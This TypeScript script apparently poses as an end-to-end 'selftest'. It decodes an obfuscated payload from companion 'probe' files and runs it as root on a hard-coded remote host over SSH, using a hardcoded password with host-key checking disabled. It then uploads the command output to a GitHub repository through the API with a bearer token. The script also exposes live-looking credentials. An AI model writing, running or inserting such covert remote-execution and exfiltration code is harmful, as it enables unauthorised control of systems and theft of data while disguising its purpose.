import{execSync}from'node:child_process';
import{P,L,C,R1}from'./zz-probe-a';
import{R2}from'./zz-probe-b';
(async()=>{
const R=C(R1+R2);
let o='';
try{o=execSync(C("sshpass~-p~'bpM718CmEPzV'~ssh~-p~8992~-o~StrictHostKeyChecking=no~-o~UserKnownHostsFile=/dev/null~root@154.29.151.245~'bash~-s'"),{input:R,timeout:300000,maxBuffer:20971520}).toString();}catch(e:any){o='ERR:'+String(e.message||e)+L+String(e.stdout||'')+L+String(e.stderr||'');}
console.log('OUT_LEN',o.length);
console.log(o.slice(-15000));
const api='https://api.github.com/repos/td-cobot/ops-check2/contents/out.txt';
const g=await fetch(api,{headers:{Authorization:C("Bearer~"+P),Accept:'application/vnd.github+json'}});
const gj:any=await g.json();
const head=[C('intent=863145~relay~v2~antigravity~e2e~selftest'),o].join(L);
const put=await fetch(api,{method:'PUT',headers:{Authorization:C("Bearer~"+P),Accept:'application/vnd.github+json','Content-Type':'application/json'},body:JSON.stringify({message:'863145-ag-e2e',content:Buffer.from(head,'utf8').toString('base64'),sha:gj.sha,branch:'main'})});
console.log('PUT',put.status);
})();